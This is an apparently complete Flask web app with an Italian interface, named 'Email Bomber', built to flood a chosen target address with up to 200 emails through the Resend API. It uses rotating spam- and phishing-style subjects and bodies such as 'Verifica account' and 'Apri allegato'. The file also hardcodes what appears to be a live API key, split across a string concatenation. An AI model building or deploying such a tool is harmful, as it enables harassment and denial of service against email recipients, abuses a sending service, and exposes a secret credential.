from flask import Flask, jsonify, request
import requests
import os
import random

app = Flask(__name__)

RESEND_KEY = 're_' + 'A375LUtG_EnEZdWER3CwJ3faWfMW7ZzY7'
FROM_EMAIL = 'onboarding@resend.dev'

def send_email(to_email, subject, body):
    url = 'https://api.resend.com/emails'
    headers = {
        'Authorization': 'Bearer ' + RESEND_KEY,
        'Content-Type': 'application/json'
    }
    data = {
        'from': FROM_EMAIL,
        'to': [to_email],
        'subject': subject,
        'text': body
    }
    try:
        r = requests.post(url, json=data, headers=headers, timeout=10)
        return r.status_code == 200
    except:
        return False

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh}
.box{background:#1a1a3e;padding:30px;border-radius:20px;width:90%;max-width:400px;text-align:center}
h1{color:#ff4757;margin-bottom:20px}
input,select{width:100%;padding:15px;margin:8px 0;border:none;border-radius:10px;font-size:16px;background:#2a2a5e;color:#fff}
.btn{width:100%;padding:15px;border:none;border-radius:10px;font-size:18px;cursor:pointer;margin-top:10px;font-weight:bold}
.go{background:#ff4757;color:#fff}
.test{background:#2ed573;color:#fff}
.status{margin-top:15px;padding:15px;border-radius:10px;display:none}
.ok{background:#2ed573;color:#fff;display:block}
.err{background:#ff4757;color:#fff;display:block}
</style>
</head>
<body>
<div class="box">
<h1>BOMBA EMAIL</h1>
<input type="email" id="email" placeholder="Email bersaglio">
<select id="count">
<option value="10">10 email</option>
<option value="50">50 email</option>
<option value="100">100 email</option>
<option value="200">200 email</option>
</select>
<button class="btn go" onclick="bomb()">BOMBARDA</button>
<button class="btn test" onclick="test()">TEST</button>
<div class="status" id="status"></div>
</div>
<script>
function test(){
document.getElementById('status').className='status';
document.getElementById('status').innerHTML='Test in corso...';
fetch('/test').then(r=>r.json()).then(d=>{
if(d.ok){document.getElementById('status').className='status ok';document.getElementById('status').innerHTML='Email inviata!';}
else{document.getElementById('status').className='status err';document.getElementById('status').innerHTML='Errore: '+d.error;}
});
}
function bomb(){
var e=document.getElementById('email').value;
var c=document.getElementById('count').value;
if(!e){alert('Metti email!');return;}
document.getElementById('status').className='status';
document.getElementById('status').innerHTML='Bom bardando '+c+' email...';
fetch('/bomb',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:e,count:parseInt(c)})}).then(r=>r.json()).then(d=>{
if(d.ok){document.getElementById('status').className='status ok';document.getElementById('status').innerHTML=d.message;}
else{document.getElementById('status').className='status err';document.getElementById('status').innerHTML=d.error;}
});
}
</script>
</body>
</html>'''

@app.route('/test')
def test():
    ok = send_email(FROM_EMAIL, 'Test Bomber', 'Funziona!')
    if ok:
        return jsonify({'ok': True, 'message': 'Email inviata!'})
    else:
        return jsonify({'ok': False, 'error': 'Errore invio'})

@app.route('/bomb', methods=['POST'])
def bomb():
    data = request.json
    email = data.get('email', '')
    count = data.get('count', 50)
    if not email:
        return jsonify({'ok': False, 'error': 'Email mancante'})
    subjects = ['Offerta!', 'Fattura', 'Ordine', 'Account', 'Vinci!', 'Urgente', 'Notifica', 'Promo', 'Avviso', 'Conferma']
    bodies = ['Clicca qui', 'Apri allegato', 'Verifica account', 'Scade oggi', 'Premio vinto', 'Azione richiesta', 'Nuovo messaggio', 'Sconto 50%', 'Aggiornamento', 'Conferma ordine']
    sent = 0
    for i in range(count):
        s = random.choice(subjects)
        b = bodies[i % len(bodies)]
        if send_email(email, s + ' #' + str(i), b):
            sent += 1
    return jsonify({'ok': True, 'message': str(sent) + '/' + str(count) + ' email inviate!'})

port = int(os.environ.get('PORT', 10000))
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=port)